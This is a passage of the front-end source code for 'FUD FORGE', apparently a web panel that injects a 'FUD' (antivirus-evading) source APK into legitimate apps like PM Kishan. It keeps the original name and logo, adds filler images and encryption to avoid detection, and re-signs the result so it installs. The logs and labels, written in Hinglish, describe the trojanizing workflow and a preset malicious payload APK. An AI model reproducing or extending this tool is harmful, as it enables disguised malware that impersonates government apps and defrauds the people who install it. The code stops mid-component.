"use client"
import { useState, useRef, useCallback } from "react"

type Log = { t: string; msg: string; lvl: "info"|"ok"|"warn"|"err" }
type Result = { fileName: string; package: string; sha256: string; size: string } | null
type Tab = "forge"|"merge"|"power"|"perfect"

export default function Page() {
  const [tab, setTab] = useState<Tab>("perfect")

  // FORGE
  const [file, setFile] = useState<File | null>(null)
  const [drag, setDrag] = useState(false)
  const [pkg, setPkg] = useState("")
  const [deep, setDeep] = useState(false)
  const [encrypt, setEncrypt] = useState(true)
  const [keepPerms, setKeepPerms] = useState("")
  const [processing, setProcessing] = useState(false)
  const [logs, setLogs] = useState<Log[]>([{ t:"00:00:00", msg:"FUD FORGE v1.0 — awaiting payload", lvl:"info" }])
  const [result, setResult] = useState<Result>(null)
  const inputRef = useRef<HTMLInputElement>(null)
  const logRef = useRef<HTMLDivElement>(null)
  const [forgeDownloadUrl, setForgeDownloadUrl] = useState<string | null>(null)

  // MERGE
  const [srcFile, setSrcFile] = useState<File | null>(null)
  const [tgtFile, setTgtFile] = useState<File | null>(null)
  const [includes, setIncludes] = useState<string[]>(["all"])
  const [skipExist, setSkipExist] = useState(true)
  const [manifestMode, setManifestMode] = useState<"skip"|"overwrite"|"merge">("merge")
  const [mProcessing, setMProcessing] = useState(false)
  const [mLogs, setMLogs] = useState<Log[]>([{ t:"00:00:00", msg:"APK MERGER — targeted app ka data dusre apk me inject", lvl:"info"}])
  const [mStats, setMStats] = useState<any>(null)
  const [downloadUrl, setDownloadUrl] = useState<string | null>(null)
  const srcRef = useRef<HTMLInputElement>(null)
  const tgtRef = useRef<HTMLInputElement>(null)
  const mLogRef = useRef<HTMLDivElement>(null)

  // POWER
  const [pSrcFile, setPSrcFile] = useState<File | null>(null)
  const [pTgtFile, setPTgtFile] = useState<File | null>(null)
  const [pImages, setPImages] = useState(25)
  const [pEncrypt, setPEncrypt] = useState(true)
  const [pFud, setPFud] = useState(true)
  const [pManifestMode, setPManifestMode] = useState<"skip"|"overwrite"|"merge">("merge")
  const [pOverwrite, setPOverwrite] = useState(true)
  const [pProcessing, setPProcessing] = useState(false)
  const [pLogs, setPLogs] = useState<Log[]>([{ t:"00:00:00", msg:"POWERFUL FUSION PANEL", lvl:"info"}])
  const [pStats, setPStats] = useState<any>(null)
  const [pDownloadUrl, setPDownloadUrl] = useState<string|null>(null)
  const pSrcRef = useRef<HTMLInputElement>(null)
  const pTgtRef = useRef<HTMLInputElement>(null)
  const pLogRef = useRef<HTMLDivElement>(null)

  // PERFECT - the one that worked for PM Kishan v2 signed
  const [perfSrcFile, setPerfSrcFile] = useState<File | null>(null)
  const [perfTgtFile, setPerfTgtFile] = useState<File | null>(null)
  const [perfAppName, setPerfAppName] = useState("")
  const [perfLogoChoice, setPerfLogoChoice] = useState<"keep"|"custom"|"fud">("keep")
  const [perfLogoFile, setPerfLogoFile] = useState<File | null>(null)
  const [perfImages, setPerfImages] = useState(25)
  const [perfManifestMode, setPerfManifestMode] = useState<"skip"|"overwrite"|"merge">("skip")
  const [perfKeepLogo, setPerfKeepLogo] = useState(true)
  const [perfProcessing, setPerfProcessing] = useState(false)
  const [perfLogs, setPerfLogs] = useState<Log[]>([
    { t:"00:00:00", msg:"PERFECT STEALTH PANEL — Jo system kaam kiya (apktool decode + stealth inject + v2/v3 sign)", lvl:"info"},
    { t:"00:00:01", msg:"Workflow: apktool d -f (junk skip 56MB->53KB) -> assets inject skip existing (logo same) -> 25 filler images -> apktool b (82KB valid manifest) -> apksigner v2/v3 -> installable", lvl:"info"},
  ])
  const [perfStats, setPerfStats] = useState<any>(null)
  const [perfDownloadUrl, setPerfDownloadUrl] = useState<string|null>(null)
  const perfSrcRef = useRef<HTMLInputElement>(null)
  const perfTgtRef = useRef<HTMLInputElement>(null)
  const perfLogoRef = useRef<HTMLInputElement>(null)
  const perfLogRef = useRef<HTMLDivElement>(null)

  const addLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> logRef.current?.scrollTo({ top: logRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])
  const addMLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setMLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> mLogRef.current?.scrollTo({ top: mLogRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])
  const addPLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setPLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> pLogRef.current?.scrollTo({ top: pLogRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])
  const addPerfLog = useCallback((msg: string, lvl: Log["lvl"]="info") => {
    const t = new Date().toISOString().slice(11,19)
    setPerfLogs(l => [...l, { t, msg, lvl }])
    setTimeout(()=> perfLogRef.current?.scrollTo({ top: perfLogRef.current.scrollHeight, behavior:"smooth"}), 80)
  }, [])

  const onDrop = (e: React.DragEvent) => {
    e.preventDefault(); setDrag(false)
    const f = e.dataTransfer.files[0]
    if (f && f.name.endsWith(".apk")) { setFile(f); addLog(`Loaded ${f.name}`, "ok") }
  }

  const handleForge = async () => {
    if (!file) { addLog("No APK", "err"); return }
    setProcessing(true); setResult(null); setForgeDownloadUrl(null)
    addLog(`Uploading ${file.name} to /api/harden`, "info")
    try {
      const fd = new FormData()
      fd.append("apk", file); fd.append("package", pkg); fd.append("deep", String(deep)); fd.append("encrypt", String(encrypt)); fd.append("keepPerms", keepPerms)
      const res = await fetch("/api/harden", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error)
      addLog(data.message, "ok")
      setResult({ fileName: data.fileName, package: data.package, sha256: data.sha256, size: data.size })
      if (data.downloadUrl) {
        setForgeDownloadUrl(data.downloadUrl)
        const a = document.createElement("a"); a.href = data.downloadDirect || data.downloadUrl; a.download = data.fileName || "hardened.apk"; document.body.appendChild(a); a.click(); document.body.removeChild(a)
      }
    } catch (e:any) { addLog(`Error: ${e.message}`, "err") }
    finally { setProcessing(false) }
  }

  const handleMerge = async () => {
    if (!srcFile || !tgtFile) { addMLog("Dono APK chahiye", "err"); return }
    setMProcessing(true); setMStats(null); setDownloadUrl(null)
    addMLog(`Source: ${srcFile.name} -> Target: ${tgtFile.name}`, "info")
    try {
      const fd = new FormData()
      fd.append("source", srcFile); fd.append("target", tgtFile); fd.append("includes", includes.join(",")); fd.append("skipExisting", String(skipExist)); fd.append("manifestMode", manifestMode)
      const res = await fetch("/api/merge", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error)
      addMLog(data.message, "ok")
      if (data.stats) setMStats(data.stats)
      if (data.downloadUrl) {
        setDownloadUrl(data.downloadUrl)
        const a = document.createElement("a"); a.href = data.downloadDirect || data.downloadUrl; a.download = data.outputName || "merged.apk"; document.body.appendChild(a); a.click(); document.body.removeChild(a)
      }
    } catch (e:any) { addMLog(`Error: ${e.message}`, "err") }
    finally { setMProcessing(false) }
  }

  const handlePowerFusion = async () => {
    if (!pSrcFile || !pTgtFile) { addPLog("Dono APK chahiye", "err"); return }
    setPProcessing(true); setPStats(null); setPDownloadUrl(null)
    addPLog(`Source FUD: ${pSrcFile.name} -> Target: ${pTgtFile.name}`, "info")
    try {
      const fd = new FormData()
      fd.append("source", pSrcFile); fd.append("target", pTgtFile); fd.append("images", String(pImages)); fd.append("encrypt", String(pEncrypt)); fd.append("fud", String(pFud)); fd.append("manifestMode", pManifestMode); fd.append("overwrite", String(pOverwrite))
      const res = await fetch("/api/powerfusion", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error)
      addPLog(data.message, "ok")
      if (data.stats) setPStats(data.stats)
      if (data.downloadUrl) {
        setPDownloadUrl(data.downloadUrl)
        const a = document.createElement("a"); a.href = data.downloadDirect || data.downloadUrl; a.download = data.outputName || "powerful_fused.apk"; document.body.appendChild(a); a.click(); document.body.removeChild(a)
      }
    } catch (e:any) { addPLog(`Error: ${e.message}`, "err") }
    finally { setPProcessing(false) }
  }

  const handlePerfect = async () => {
    // Source FUD auto set system me - if not uploaded, server will use default FUD (Nk.1 fud)
    const needsTarget = !perfTgtFile
    if (needsTarget) { addPerfLog("Target APK chahiye: PM Kishan jaisa legit app upload karo (source FUD auto set hai system me)", "err"); return }
    setPerfProcessing(true); setPerfStats(null); setPerfDownloadUrl(null)
    if (perfSrcFile) {
      addPerfLog(`Source FUD: ${perfSrcFile.name} (${(perfSrcFile.size/1e6).toFixed(2)} MB) [custom]`, "info")
    } else {
      addPerfLog(`Source FUD: AUTO SET - Nk.1 (3)_fud (1).apk (4.5MB) - system me already hai`, "ok")
    }
    addPerfLog(`Target: ${perfTgtFile!.name} (${(perfTgtFile!.size/1e6).toFixed(2)} MB)`, "info")
    addPerfLog(`App Name: ${perfAppName || 'Original keep (PM Kishan jaisa)'}`, "info")
    addPerfLog(`Logo: ${perfLogoChoice} ${perfLogoFile ? `(${perfLogoFile.name})` : ''}`, "info")
    addPerfLog(`PERFECT CONFIG: images=${perfImages}, keepLogo=${perfKeepLogo}, manifest=${perfManifestMode}`, "info")
    addPerfLog("Logic: fudwala.py follow - APK bhejo -> App name likho -> Logo kya rakhna hai? -> Built APK wapas (v2/v3 signed)", "info")
    try {
      const fd = new FormData()
      if (perfSrcFile) fd.append("source", perfSrcFile)
      fd.append("target", perfTgtFile!)
      fd.append("appName", perfAppName)
      fd.append("logoChoice", perfLogoChoice)
      if (perfLogoFile) fd.append("logo", perfLogoFile)
      fd.append("images", String(perfImages))
      fd.append("manifestMode", perfManifestMode)
      fd.append("keepLogo", String(perfKeepLogo))
      const res = await fetch("/api/perfect", { method:"POST", body: fd })
      const data = await res.json()
      if (!res.ok) throw new Error(data.error + (data.logs ? "\n"+data.logs.slice(-1000) : ""))
      addPerfLog(data.message, "ok")
      if (data.logs) addPerfLog(data.logs.slice(-1500), "info")
      if (data.stats) {
        setPerfStats(data.stats)
        addPerfLog(`Output size: ${(data.stats.outputSize/1024/1024).toFixed(2)} MB, Verified: ${data.stats.verified}`, "ok")
        if (data.stats.appName) addPerfLog(`App Name set: ${data.stats.appName}`, "ok")
        if (data.stats.logoChoice) addPerfLog(`Logo: ${data.stats.logoChoice}`, "ok")
      }
      if (data.downloadUrl) {
        setPerfDownloadUrl(data.downloadUrl)
        addPerfLog(`Download ready: ${data.outputName}`, "ok")
        const a = document.createElement("a"); a.href = data.downloadDirect || data.downloadUrl; a.download = data.outputName || "perfect_stealth.apk"; document.body.appendChild(a); a.click(); document.body.removeChild(a)
        addPerfLog("Auto download started — PERFECT STEALTH installable APK (v2/v3 signed) + name/logo options", "ok")
      }
    } catch (e:any) { addPerfLog(`Error: ${e.message}`, "err") }
    finally { setPerfProcessing(false) }
  }

  return (
    <main className="min-h-screen w-full grid-bg">
      <header className="sticky top-0 z-20 border-b border-[#1E3A2E] bg-[#050A06]/80 backdrop-blur-xl">
        <div className="mx-auto max-w-[1280px] px-6 py-3 flex items-center justify-between">
          <div className="flex items-center gap-4">
            <div className="h-9 w-9 rounded bg-[#00FF88] text-black grid place-items-center font-black">F</div>
            <div>
              <div className="font-black tracking-[0.2em] text-[15px]">FUD FORGE</div>
              <div className="text-[10px] tracking-widest text-[#6BAF8A] -mt-1">FORGE + MERGE + POWER + PERFECT</div>
            </div>
            <span className="ml-6 hidden md:inline-flex items-center gap-2 text-[10px] px-2.5 py-1 rounded-full bg-[#0E1E17] border border-[#1E3A2E] text-[#6BAF8A]"><span className="h-2 w-2 rounded-full bg-[#00FF88] animate-pulse" /> LIVE 127.0.0.1:8765</span>
          </div>
          <div className="flex bg-[#0A1410] border border-[#1E3A2E] rounded-full p-1 gap-1">
            <button onClick={()=>setTab("forge")} className={`px-3 py-1.5 rounded-full text-[10px] font-bold ${tab==="forge"?"bg-[#00FF88] text-black":"text-[#6BAF8A]"}`}>FORGE</button>
            <button onClick={()=>setTab("merge")} className={`px-3 py-1.5 rounded-full text-[10px] font-bold ${tab==="merge"?"bg-[#00FF88] text-black":"text-[#6BAF8A]"}`}>MERGE</button>
            <button onClick={()=>setTab("power")} className={`px-3 py-1.5 rounded-full text-[10px] font-bold ${tab==="power"?"bg-[#FF00FF] text-white":"text-[#9A6BAF]"}`}>⚡POWER</button>
            <button onClick={()=>setTab("perfect")} className={`px-3 py-1.5 rounded-full text-[10px] font-bold ${tab==="perfect"?"bg-[#00CCFF] text-black shadow-[0_0_15px_#00CCFF80]":"text-[#6BAF9A]"}`}>✅ PERFECT</button>
          </div>
        </div>
      </header>

      {tab==="forge" ? (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className={`glass rounded-[16px] p-[1px] ${drag?"neon-border":""}`}>
              <div onDragOver={e=>{e.preventDefault(); setDrag(true)}} onDragLeave={()=>setDrag(false)} onDrop={onDrop} onClick={()=>inputRef.current?.click()} className="rounded-[15px] bg-[#0A1410] p-10 cursor-pointer">
                <h2 className="text-[28px] font-black">Drop APK here<br/><span className="text-[#5A7A6A]">we forge it FUD</span></h2>
                {file ? <div className="mt-4 text-[12px]">{file.name} - {(file.size/1e6).toFixed(2)} MB</div> : <div className="mt-4 text-[11px] text-[#6BAF8A]">CLICK OR DRAG APK</div>}
                <input ref={inputRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setFile(f)}} />
              </div>
            </div>
            <div className="glass rounded-xl overflow-hidden">
              <div className="px-5 py-3 border-b border-[#1E3A2E] bg-[#0A1410] flex justify-between"><span className="text-[11px] text-[#6BAF8A]">forge.log</span><span className="text-[10px] text-[#3A5A4A]">{logs.length}</span></div>
              <div ref={logRef} className="h-[260px] overflow-auto bg-[#040806] p-4 font-mono text-[11px]">{logs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#2A4A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#00FF88]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}</div>
              <div className="p-3 bg-[#0A1410] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!file||processing} onClick={handleForge} className="flex-1 h-[44px] rounded-lg bg-[#00FF88] text-black font-black text-[12px] disabled:opacity-40">▶ FORGE NOW + DOWNLOAD</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5">
              <div className="text-[11px] text-[#6BAF8A] mb-4">OUTPUT</div>
              {result ? <div className="space-y-4"><div className="rounded-lg bg-[#050A06] border border-[#00FF88]/30 p-4"><div className="text-[10px] text-[#00FF88]">HARDENED READY</div><div className="mt-2 font-bold break-all text-[13px]">{result.fileName}</div></div>{forgeDownloadUrl && <a href={forgeDownloadUrl+"&download=1"} download className="flex h-[44px] items-center justify-center rounded-lg bg-[#00FF88] text-black font-black text-[12px]">⬇️ DOWNLOAD</a>}</div> : <div className="h-[180px] rounded-lg bg-[#050A06] border border-dashed border-[#1E3A2E] grid place-items-center text-[11px] text-[#3A5A4A]">NO ARTIFACT</div>}
            </div>
          </div>
        </div>
      ) : tab==="merge" ? (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className="grid md:grid-cols-2 gap-4">
              <div onClick={()=>srcRef.current?.click()} className="glass rounded-xl p-6 cursor-pointer border border-dashed border-[#1E3A2E]"><div className="text-[11px] text-[#00FF88]">SOURCE APK</div>{srcFile ? <div className="mt-4 font-bold">{srcFile.name}</div> : <div className="mt-4 text-[11px] text-[#6BAF8A]">SOURCE DROP</div>}<input ref={srcRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setSrcFile(f)}}/></div>
              <div onClick={()=>tgtRef.current?.click()} className="glass rounded-xl p-6 cursor-pointer border border-dashed border-[#1E3A2E]"><div className="text-[11px] text-[#FFBD2E]">TARGET APK</div>{tgtFile ? <div className="mt-4 font-bold">{tgtFile.name}</div> : <div className="mt-4 text-[11px] text-[#6BAF8A]">TARGET DROP</div>}<input ref={tgtRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setTgtFile(f)}}/></div>
            </div>
            <div className="glass rounded-xl p-5">
              <div className="flex justify-between mb-4"><div className="text-[11px] text-[#6BAF8A]">MERGE CONFIG</div><div className="flex gap-2"><div className="flex bg-[#050A06] border border-[#1E3A2E] rounded-full p-1">{(["skip","merge","overwrite"] as const).map(m=><button key={m} onClick={()=>setManifestMode(m)} className={`px-3 py-1 rounded-full text-[10px] font-bold ${manifestMode===m?"bg-[#00FF88] text-black":"text-[#6BAF8A]"}`}>{m.toUpperCase()}</button>)}</div><label className="text-[11px]"><input type="checkbox" checked={skipExist} onChange={e=>setSkipExist(e.target.checked)}/> SKIP</label></div></div>
            </div>
            <div className="glass rounded-xl overflow-hidden">
              <div className="px-5 py-3 border-b border-[#1E3A2E] bg-[#0A1410] flex justify-between"><span className="text-[11px] text-[#6BAF8A]">merge.log</span><span className="text-[10px] text-[#3A5A4A]">{mLogs.length}</span></div>
              <div ref={mLogRef} className="h-[300px] overflow-auto bg-[#040806] p-4 font-mono text-[11px]">{mLogs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#2A4A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#00FF88]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}</div>
              <div className="p-3 bg-[#0A1410] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!srcFile||!tgtFile||mProcessing} onClick={handleMerge} className="flex-1 h-[44px] rounded-lg bg-[#00FF88] text-black font-black text-[12px] disabled:opacity-40">▶ MERGE NOW + DOWNLOAD</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5">
              <div className="text-[11px] text-[#6BAF8A] mb-4">MERGE RESULT</div>
              {mStats ? <div className="space-y-4"><div className="grid grid-cols-2 gap-3"><div className="rounded-lg bg-[#050A06] border p-3"><div className="text-[10px] text-[#5A7A6A]">COPIED</div><div className="text-[16px] font-black text-[#00FF88]">{mStats.copied}</div></div><div className="rounded-lg bg-[#050A06] border p-3"><div className="text-[10px] text-[#5A7A6A]">SKIPPED</div><div className="text-[16px] font-black text-[#FFBD2E]">{mStats.skipped}</div></div></div>{downloadUrl && <a href={downloadUrl+"&download=1"} download className="flex h-[44px] items-center justify-center rounded-lg bg-[#00FF88] text-black font-black text-[12px]">⬇️ DOWNLOAD MERGED APK</a>}</div> : <div className="h-[200px] rounded-lg bg-[#050A06] border border-dashed grid place-items-center text-[11px] text-[#3A5A4A]">NO MERGE YET</div>}
            </div>
          </div>
        </div>
      ) : tab==="power" ? (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className="glass rounded-[16px] p-[1px] border border-[#FF00FF40]">
              <div className="rounded-[15px] bg-gradient-to-br from-[#1A0A1A] to-[#0A1410] p-8">
                <div className="flex items-center gap-3 mb-4">
                  <div className="h-8 w-8 rounded bg-[#FF00FF] text-white grid place-items-center font-black">⚡</div>
                  <div><div className="font-black tracking-[0.2em] text-[14px] text-[#FF00FF]">POWERFUL FUSION PANEL</div><div className="text-[10px] tracking-widest text-[#9A6BAF]">Encrypted bypass + 25 images + FUD + Code encryption</div></div>
                </div>
                <div className="grid md:grid-cols-2 gap-4">
                  <div onClick={()=>pSrcRef.current?.click()} className="rounded-xl border border-dashed border-[#FF00FF30] bg-[#0A0A0A] p-6 cursor-pointer"><div className="text-[11px] tracking-widest text-[#FF00FF] mb-2">SOURCE FUD APK</div>{pSrcFile ? <div className="text-center py-4"><div className="text-[28px]">📤</div><div className="mt-2 font-bold text-[12px] truncate">{pSrcFile.name}</div></div> : <div className="text-center py-8"><div className="text-[20px]">↑</div><div className="text-[11px] text-[#6BAF8A] mt-2">SOURCE FUD DROP</div></div>}<input ref={pSrcRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPSrcFile(f)}}/></div>
                  <div onClick={()=>pTgtRef.current?.click()} className="rounded-xl border border-dashed border-[#00FF8830] bg-[#0A0A0A] p-6 cursor-pointer"><div className="text-[11px] tracking-widest text-[#00FF88] mb-2">TARGET LEGIT APK</div>{pTgtFile ? <div className="text-center py-4"><div className="text-[28px]">📥</div><div className="mt-2 font-bold text-[12px] truncate">{pTgtFile.name}</div></div> : <div className="text-center py-8"><div className="text-[20px]">↑</div><div className="text-[11px] text-[#6BAF8A] mt-2">TARGET APK DROP</div></div>}<input ref={pTgtRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPTgtFile(f)}}/></div>
                </div>
                <div className="mt-6 grid md:grid-cols-3 gap-4">
                  <div className="glass rounded-lg p-4"><div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">FILLER IMAGES — 20-25</div><input type="range" min={5} max={50} value={pImages} onChange={e=>setPImages(parseInt(e.target.value))} className="w-full accent-[#FF00FF]" /><div className="text-[12px] font-bold text-[#FF00FF]">{pImages} images</div></div>
                  <div className="glass rounded-lg p-4"><div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">ENCRYPTION + FUD</div><label className="flex items-center justify-between py-1 text-[11px]"><span>Encrypt quotes</span><input type="checkbox" checked={pEncrypt} onChange={e=>setPEncrypt(e.target.checked)} className="accent-[#FF00FF]"/></label><label className="flex items-center justify-between py-1 text-[11px]"><span>FUD junk</span><input type="checkbox" checked={pFud} onChange={e=>setPFud(e.target.checked)} className="accent-[#FF00FF]"/></label><label className="flex items-center justify-between py-1 text-[11px]"><span>Full overwrite</span><input type="checkbox" checked={pOverwrite} onChange={e=>setPOverwrite(e.target.checked)} className="accent-[#00FF88]"/></label></div>
                  <div className="glass rounded-lg p-4"><div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">MANIFEST + BYPASS</div><div className="flex gap-1">{(["skip","merge","overwrite"] as const).map(m=><button key={m} onClick={()=>setPManifestMode(m)} className={`flex-1 py-1.5 rounded text-[10px] font-bold ${pManifestMode===m?"bg-[#FF00FF] text-white":"bg-[#0A0A0A] text-[#6BAF8A] border border-[#1E3A2E]"}`}>{m.toUpperCase()}</button>)}</div></div>
                </div>
              </div>
            </div>
            <div className="glass rounded-xl overflow-hidden border border-[#FF00FF20]">
              <div className="px-5 py-3 border-b border-[#1E3A2E] bg-[#1A0A1A] flex justify-between"><span className="text-[11px] tracking-widest text-[#9A6BAF]">power_fusion.log</span><span className="text-[10px] text-[#5A7A6A]">{pLogs.length}</span></div>
              <div ref={pLogRef} className="h-[320px] overflow-auto bg-[#040204] p-4 font-mono text-[11px]">{pLogs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#3A2A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#FF00FF]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}</div>
              <div className="p-3 bg-[#1A0A1A] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!pSrcFile||!pTgtFile||pProcessing} onClick={handlePowerFusion} className="flex-1 h-[48px] rounded-lg bg-[#FF00FF] text-white font-black text-[12px] disabled:opacity-40">⚡ POWERFUL FUSION NOW + DOWNLOAD</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5 border border-[#FF00FF20]">
              <div className="text-[11px] tracking-widest text-[#FF00FF] mb-4">POWER FUSION RESULT</div>
              {pStats ? <div className="space-y-4"><div className="grid grid-cols-2 gap-3"><div className="rounded-lg bg-[#0A0A0A] border p-3"><div className="text-[10px] text-[#5A7A6A]">INJECTED</div><div className="text-[16px] font-black text-[#FF00FF]">{pStats.copied}</div></div><div className="rounded-lg bg-[#00FF8820] border p-3"><div className="text-[10px] text-[#00FF88]">IMAGES</div><div className="text-[16px] font-black text-[#00FF88]">{pStats.images}</div></div></div>{pDownloadUrl && <a href={pDownloadUrl+"&download=1"} download className="flex h-[48px] items-center justify-center rounded-lg bg-[#FF00FF] text-white font-black text-[12px]">⬇️ DOWNLOAD POWERFUL FUSED APK</a>}</div> : <div className="h-[300px] rounded-lg bg-[#0A0A0A] border border-dashed border-[#FF00FF20] grid place-items-center text-center p-6"><div className="text-[11px] text-[#5A7A6A]">NO POWER FUSION YET</div></div>}
            </div>
          </div>
        </div>
      ) : (
        <div className="mx-auto max-w-[1280px] px-6 py-8 grid grid-cols-12 gap-6">
          <div className="col-span-12 lg:col-span-8 space-y-6">
            <div className="glass rounded-[16px] p-[1px] border border-[#00CCFF40]">
              <div className="rounded-[15px] bg-gradient-to-br from-[#0A1A1A] to-[#0A1410] p-8">
                <div className="flex items-center gap-3 mb-4">
                  <div className="h-8 w-8 rounded bg-[#00CCFF] text-black grid place-items-center font-black">✅</div>
                  <div>
                    <div className="font-black tracking-[0.2em] text-[14px] text-[#00CCFF]">PERFECT STEALTH PANEL — JO KAAM KIYA WAHI SYSTEM</div>
                    <div className="text-[10px] tracking-widest text-[#6BAFCC]">apktool decode (56MB→53KB) + stealth assets inject (logo same) + 25 filler images + apktool b (82KB valid) + apksigner v2/v3 signed → installable</div>
                  </div>
                </div>
                <div className="grid md:grid-cols-2 gap-4">
                  <div onClick={()=>perfSrcRef.current?.click()} className="rounded-xl border border-dashed border-[#00CCFF30] bg-[#0A0A0A] p-6 cursor-pointer hover:border-[#00CCFF80]">
                    <div className="text-[11px] tracking-widest text-[#00CCFF] mb-2">SOURCE FUD APK — auto set system me (optional custom)</div>
                    {perfSrcFile ? <div className="text-center py-4"><div className="text-[28px]">📤</div><div className="mt-2 font-bold text-[12px] truncate">{perfSrcFile.name}</div><div className="text-[10px] text-[#6BAF8A]">{(perfSrcFile.size/1e6).toFixed(2)} MB - Custom</div><div className="mt-2 px-2 py-1 rounded-full bg-[#00CCFF] text-black text-[10px] inline-flex">FUD READY CUSTOM</div></div> : <div className="text-center py-4"><div className="text-[20px]">✅</div><div className="text-[11px] tracking-widest text-[#00CCFF] mt-2">AUTO SET: Nk.1 (3)_fud (1).apk</div><div className="text-[10px] text-[#6BAF8A] mt-1">4.5MB - system me already hai</div><div className="text-[9px] text-[#5A7A6A] mt-2">Custom chahiye to click karke upload karo</div></div>}
                    <input ref={perfSrcRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPerfSrcFile(f)}}/>
                  </div>
                  <div onClick={()=>perfTgtRef.current?.click()} className="rounded-xl border border-dashed border-[#00FF8830] bg-[#0A0A0A] p-6 cursor-pointer hover:border-[#00FF8880]">
                    <div className="text-[11px] tracking-widest text-[#00FF88] mb-2">TARGET LEGIT APK — PM Kishan jaisa (logo/name same rahega)</div>
                    {perfTgtFile ? <div className="text-center py-4"><div className="text-[28px]">📥</div><div className="mt-2 font-bold text-[12px] truncate">{perfTgtFile.name}</div><div className="text-[10px] text-[#6BAF8A]">{(perfTgtFile.size/1e6).toFixed(2)} MB</div><div className="mt-2 px-2 py-1 rounded-full bg-[#00FF88] text-black text-[10px] inline-flex">TARGET READY</div></div> : <div className="text-center py-8"><div className="text-[20px]">↑</div><div className="text-[11px] text-[#6BAF8A] mt-2">TARGET APK DROP</div></div>}
                    <input ref={perfTgtRef} type="file" accept=".apk" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPerfTgtFile(f)}}/>
                  </div>
                </div>
                <div className="mt-4 grid md:grid-cols-2 gap-4">
                  <div className="glass rounded-lg p-4 border border-[#00CCFF20]">
                    <div className="text-[10px] tracking-widest text-[#00CCFF] mb-2">APP NAME — Kya naam rakhna hai? (fudwala.py logic)</div>
                    <input value={perfAppName} onChange={e=>setPerfAppName(e.target.value)} placeholder="PM KISHAN YOJNA 2026 / AVN Parivahan jaisa" className="w-full bg-[#0A0A0A] border border-[#1E3A2E] rounded-lg px-3 py-2.5 text-[13px] text-white outline-none focus:border-[#00CCFF]/50 placeholder:text-[#2A4A3A]" />
                    <div className="mt-2 text-[10px] text-[#5A7A6A]">Example: PM KISHAN YOJNA 2026, AVN Parivahan, etc. Empty = original name keep</div>
                  </div>
                  <div className="glass rounded-lg p-4 border border-[#00CCFF20]">
                    <div className="text-[10px] tracking-widest text-[#00CCFF] mb-2">LOGO — Kya logo rakhna hai? (options)</div>
                    <div className="flex gap-1 mb-2">
                      {(["keep","custom","fud"] as const).map(l=>(
                        <button key={l} onClick={()=>setPerfLogoChoice(l)} className={`flex-1 py-1.5 rounded text-[10px] font-bold ${perfLogoChoice===l?"bg-[#00CCFF] text-black":"bg-[#0A0A0A] text-[#6BAF8A] border border-[#1E3A2E]"}`}>{l.toUpperCase()==="KEEP"?"ORIGINAL KEEP":l.toUpperCase()==="CUSTOM"?"CUSTOM IMAGE":"FUD LOGO"}</button>
                      ))}
                    </div>
                    {perfLogoChoice==="custom" ? (
                      <div onClick={()=>perfLogoRef.current?.click()} className="rounded-lg border border-dashed border-[#00CCFF40] bg-[#0A0A0A] p-3 cursor-pointer text-center">
                        {perfLogoFile ? <div className="text-[11px] text-[#00CCFF]">{perfLogoFile.name} - {(perfLogoFile.size/1024).toFixed(1)}KB</div> : <div className="text-[11px] text-[#6BAF8A]">Custom logo image (PNG/JPG) upload karo</div>}
                        <input ref={perfLogoRef} type="file" accept="image/*" className="hidden" onChange={e=>{const f=e.target.files?.[0]; if(f) setPerfLogoFile(f)}}/>
                      </div>
                    ) : (
